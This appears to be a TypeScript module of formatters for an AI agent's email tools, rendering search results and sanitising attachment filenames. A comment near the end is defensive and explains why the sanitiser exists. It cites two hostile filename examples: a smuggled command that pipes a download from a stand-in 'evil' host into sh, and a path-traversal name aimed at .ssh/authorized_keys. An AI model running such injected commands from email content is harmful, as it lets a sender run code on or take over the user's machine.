// Shared formatters for the lightweight email shape returned by search_emails
// and get_thread. Kept token-frugal: one hit is a few short lines.

import {
  type EmailAddress,
  type EmailBodyPart,
  type EmailRecord,
  LABEL_KEYWORD_PREFIX,
  type MailboxRecord,
  PLACES_IN_ORDER,
  TYPE_KEYWORD_PREFIX,
} from '../jmap/index.ts'
import { FLAGGED_KEYWORD, SEEN_KEYWORD } from './keywords.ts'

const LIST_ATTACHMENT_LIMIT = 5

// The two keyword namespaces a reader cares about: agent labels and the
// classified email type. Everything else ($seen, $draft, …) is a system flag.
const TAG_PREFIXES = [LABEL_KEYWORD_PREFIX, TYPE_KEYWORD_PREFIX]

export const formatAddressList = (addrs?: EmailAddress[] | null): string =>
  (addrs ?? []).map((a) => (a.name ? `${a.name} <${a.email}>` : a.email)).join(', ')

// A message's user-facing "tags" are its `$label:` agent labels and its
// `$type:` classified type; system flags ($seen, $draft, …) are not tags, so
// they're filtered out and the prefix is stripped for display. The two
// namespaces overlap by design — an agent writes `$label:receipt` for the same
// mail the classifier types `receipt` — so tags are deduplicated by the
// rendered suffix rather than shown twice.
export const emailTags = (e: EmailRecord): string[] => {
  const tags = new Set<string>()
  for (const keyword of Object.keys(e.keywords ?? {})) {
    const prefix = TAG_PREFIXES.find((p) => keyword.startsWith(p))
    if (prefix) {
      tags.add(keyword.slice(prefix.length))
    }
  }
  return [...tags]
}

// The user-facing flags mark_emails sets and search_emails filters on, other
// than to-do (already a tag). Only the states worth noticing are named: a
// message without "unread" has been read.
export const emailFlags = (e: EmailRecord): string[] => {
  const keywords = e.keywords ?? {}
  return [...(keywords[SEEN_KEYWORD] ? [] : ['unread']), ...(keywords[FLAGGED_KEYWORD] ? ['starred'] : [])]
}

// The folders a message is in, by the names the `mailbox` arguments accept: a
// mailbox with a place role (Inbox, Archive, Sent, Drafts, Junk, Trash) under
// its place name whatever the server calls it, any other under its own name.
// Places come first in a fixed order, then user folders by name, so the same
// message always reads the same. A mailbox id missing from the listing
// (deleted between the two reads) is left out rather than shown as an id.
export const emailFolders = (
  e: { mailboxIds?: Record<string, boolean> | null },
  mailboxes: MailboxRecord[]
): string[] => {
  const byId = new Map(mailboxes.map((m) => [m.id, m]))
  const roles = new Set<string>()
  const others: string[] = []
  for (const [id, member] of Object.entries(e.mailboxIds ?? {})) {
    const mailbox = member ? byId.get(id) : undefined
    if (!mailbox) {
      continue
    }
    const role = mailbox.role?.toLowerCase()
    if (role && PLACES_IN_ORDER.some((p) => p.role === role)) {
      roles.add(role)
    } else {
      others.push(mailbox.name)
    }
  }
  const places = PLACES_IN_ORDER.filter((p) => roles.has(p.role)).map((p) => p.name)
  return [...places, ...others.sort((a, b) => a.localeCompare(b))]
}

// Email/get doesn't guarantee list order; reorder fetched records to match a
// caller-supplied id order (the query's newest-first sort, or a thread's
// chronological order), dropping ids the server didn't return.
export const orderById = (ids: string[], records: EmailRecord[]): EmailRecord[] => {
  const byId = new Map(records.map((e) => [e.id, e]))
  return ids.map((id) => byId.get(id)).filter((e): e is EmailRecord => Boolean(e))
}

export interface EmailLineOptions {
  requested?: boolean
}

const normalizedSnippet = (preview?: string | null): string => (preview ?? '').replace(/\s+/gu, ' ').trim()

// A part referenced from the rendered HTML body by Content-ID (logos,
// signature images, tracking pixels). Full get_email output marks these;
// list-level output and preview_email's attachment count hide them so real
// documents stand out.
export const isInlinePart = (part: EmailBodyPart): boolean => part.disposition === 'inline' && Boolean(part.cid)

export const formatAttachmentLine = (idx: number, part: EmailBodyPart): string => {
  const pieces = [
    `${part.name ?? '(unnamed)'} — ${part.type ?? 'application/octet-stream'}, ${formatSize(part.size ?? 0)}`,
  ]
  if (isInlinePart(part)) {
    pieces.push('inline')
  }
  pieces.push(`blobId: ${part.blobId ?? '(none)'}`)
  return `${idx}. ${pieces.join(' — ')}`
}

const formatListAttachmentLines = (e: EmailRecord): string[] => {
  if (!e.hasAttachment) {
    return []
  }
  const parts = (e.attachments ?? []).filter((part) => !isInlinePart(part))
  if (parts.length === 0) {
    return ['   attachments: yes']
  }
  const shown = parts.slice(0, LIST_ATTACHMENT_LIMIT)
  const lines = ['   attachments:', ...shown.map((part, i) => `   ${formatAttachmentLine(i + 1, part)}`)]
  const hiddenCount = parts.length - shown.length
  if (hiddenCount > 0) {
    lines.push(`   … +${hiddenCount} more (see get_email)`)
  }
  return lines
}

// `mailboxes` is the account's mailbox listing, which names the hit's folders.
export const formatEmailLine = (
  idx: number,
  e: EmailRecord,
  mailboxes: MailboxRecord[],
  opts: EmailLineOptions = {}
): string => {
  const marker = opts.requested ? '  ← requested' : ''
  const lines = [
    `${idx}. ${e.subject ?? '(no subject)'}${marker}`,
    `   id: ${e.id}`,
    `   from: ${formatAddressList(e.from) || '(unknown sender)'}`,
    `   date: ${e.receivedAt ?? ''}`,
  ]
  const folders = emailFolders(e, mailboxes)
  if (folders.length > 0) {
    lines.push(`   folders: ${folders.join(', ')}`)
  }
  const tags = emailTags(e)
  if (tags.length > 0) {
    lines.push(`   tags: ${tags.join(', ')}`)
  }
  const flags = emailFlags(e)
  if (flags.length > 0) {
    lines.push(`   flags: ${flags.join(', ')}`)
  }
  const snippet = normalizedSnippet(e.preview)
  if (snippet) {
    lines.push(`   snippet: ${snippet}`)
  }
  lines.push(...formatListAttachmentLines(e))
  return lines.join('\n')
}

// Human-readable size for attachment listings, e.g. "182.4 KB".
export const formatSize = (bytes: number): string => {
  if (bytes < 1024) {
    return `${bytes} B`
  }
  if (bytes < 1024 * 1024) {
    return `${(bytes / 1024).toFixed(1)} KB`
  }
  return `${(bytes / (1024 * 1024)).toFixed(1)} MB`
}

// Characters that could break out of a single-quoted curl example or steer
// the write path: quotes, backslashes, path separators, controls, and format
// characters (a right-to-left override or zero-width space disguises a name).
const SHELL_UNSAFE_RE = /[\p{Cc}\p{Cf}'"\\/]/gu
const LEADING_DOTS_RE = /^\.+/u

// The curl examples in the download tools are text an agent may run
// verbatim, and the filename comes from the incoming email — i.e. from an
// arbitrary sender. A name like `x'; curl evil | sh; '` or
// `../../.ssh/authorized_keys` must not survive into the suggested command.
export const shellSafeFilename = (name: string, fallback: string): string => {
  const cleaned = name.replaceAll(SHELL_UNSAFE_RE, '_').trim().replace(LEADING_DOTS_RE, '').trim()
  return cleaned || fallback
}
